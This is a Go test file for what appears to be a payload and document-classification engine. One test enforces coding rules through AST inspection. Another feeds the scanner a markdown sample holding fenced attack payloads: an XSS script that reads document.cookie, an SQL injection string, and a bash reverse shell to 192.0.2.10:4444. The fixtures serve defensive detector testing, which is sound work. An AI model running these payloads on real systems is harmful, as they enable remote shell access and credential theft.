package secvec

import (
	"go/ast"
	"go/parser"
	"go/token"
	"path/filepath"
	"strings"
	"testing"

	"github.com/yaklang/minirehs/ragel"
)

// TestZeroImperativeStringRescans enforces at AST level that the hot payload/document
// embedding pipeline uses one merged declarative Ragel ScanStream walk with zero
// "bytes" imports, zero imperative strings rescan calls, and zero secondary ScanStream helpers.
func TestZeroImperativeStringRescans(t *testing.T) {
	files := []string{
		"payload_embed.go",
		"payload_primitives.go",
		"document.go",
		"segmenter.go",
		"canonical.go",
		"compiled_rules.go",
	}
	ruleFiles, err := filepath.Glob("rules_*.go")
	if err != nil {
		t.Fatalf("glob rules_*.go failed: %v", err)
	}
	files = append(files, ruleFiles...)

	bannedStringsFuncs := map[string]bool{
		"Contains":      true,
		"ContainsAny":   true,
		"ContainsRune":  true,
		"HasPrefix":     true,
		"HasSuffix":     true,
		"Index":         true,
		"IndexAny":      true,
		"IndexByte":     true,
		"IndexFunc":     true,
		"LastIndex":     true,
		"LastIndexAny":  true,
		"LastIndexByte": true,
		"LastIndexFunc": true,
		"Count":         true,
		"Trim":          true,
		"TrimLeft":      true,
		"TrimRight":     true,
		"TrimSpace":     true,
		"TrimPrefix":    true,
		"TrimSuffix":    true,
	}
	bannedHelpers := map[string]bool{
		"hasPrefixFold":     true,
		"hasSuffixFold":     true,
		"indexFoldASCII":    true,
		"hasFoldLiteral":    true,
		"lowerView":         true,
		"scanTextRuleFlags": true,
		"scanHTTPWireFlags": true,
	}

	fset := token.NewFileSet()
	for _, fname := range files {
		f, err := parser.ParseFile(fset, fname, nil, 0)
		if err != nil {
			t.Fatalf("parse %s: %v", fname, err)
		}
		for _, imp := range f.Imports {
			if strings.Trim(imp.Path.Value, `"`) == "bytes" {
				t.Errorf("%s: forbidden import \"bytes\" in single-walk pipeline", fname)
			}
		}
		ast.Inspect(f, func(n ast.Node) bool {
			call, ok := n.(*ast.CallExpr)
			if !ok {
				return true
			}
			pos := fset.Position(call.Pos())
			switch fn := call.Fun.(type) {
			case *ast.Ident:
				if bannedHelpers[fn.Name] {
					t.Errorf("%s:%d: forbidden imperative helper call %s()", fname, pos.Line, fn.Name)
				}
			case *ast.SelectorExpr:
				if bannedHelpers[fn.Sel.Name] {
					t.Errorf("%s:%d: forbidden imperative helper call %s()", fname, pos.Line, fn.Sel.Name)
				}
				if pkg, ok := fn.X.(*ast.Ident); ok && pkg.Name == "strings" && bannedStringsFuncs[fn.Sel.Name] {
					t.Errorf("%s:%d: forbidden rescan call strings.%s()", fname, pos.Line, fn.Sel.Name)
				}
			}
			return true
		})
	}

	eng := getRulesEngine()
	if mods := eng.prog.Modules(); len(mods) != 6 {
		t.Fatalf("expected 6 merged Ragel modules, got %d (%v)", len(mods), mods)
	}
	if nProd := eng.prog.NumProductDFAs(); nProd < 1 {
		t.Fatalf("expected >= 1 compiled ProductDFA, got %d", nProd)
	}
	if info := eng.prog.Info(); info.NumAlwaysOn != 0 {
		t.Fatalf("expected 0 always-on Teddy patterns, got %d", info.NumAlwaysOn)
	}
}

func TestFourteenBacktickMarkdownFenceSingleToggle(t *testing.T) {
	eng := getRulesEngine()
	fence14 := strings.Repeat("`", 14)

	doc := "# Security Testing Examples\n\n" +
		"Below are common reference payloads used in the security assessment guide for the staging environment.\n" +
		"Always execute the checks strictly in the isolated lab with proper authorization.\n\n" +
		fence14 + "markdown\n" +
		"<script>alert(document.cookie)</script>\n" +
		"1' OR '1'='1\n" +
		"bash -i >& /dev/tcp/192.0.2.10/4444 0>&1\n" +
		fence14 + "\n\n" +
		"Please ensure that all input validation controls in the gateway block the examples above with zero bypasses before shipping.\n"

	ws := eng.acquireWorkspace()
	defer eng.releaseWorkspace(ws)

	endCtx, err := eng.prog.ScanStream([]byte(doc), 0, ragel.StreamOptions{}, ws.sc)
	if err != nil {
		t.Fatalf("ScanStream failed: %v", err)
	}
	if (endCtx & ragel.CtxMarkdownFence) != 0 {
		t.Fatalf("expected CtxMarkdownFence closed after balanced 14-backtick fences, endCtx=%#x", endCtx)
	}
	if unf := ws.sc.TrackUnfencedHits(ragel.TrackRaw, eng.ids.xssScriptOpen); unf != 0 {
		t.Fatalf("expected 0 unfenced xssScriptOpen hits inside 14-backtick fence, got %d", unf)
	}
	if unf := ws.sc.TrackUnfencedHits(ragel.TrackRaw, eng.ids.cmdShellExec); unf != 0 {
		t.Fatalf("expected 0 unfenced cmdShellExec hits inside 14-backtick fence, got %d", unf)
	}

	rep := AnalyzeDocument([]byte(doc), SensitivityBalanced)
	if rep.DominantGenre == "attack" {
		t.Fatalf("expected 14-backtick fenced doc not to classify as DominantGenre=attack; report=%+v", rep)
	}
}
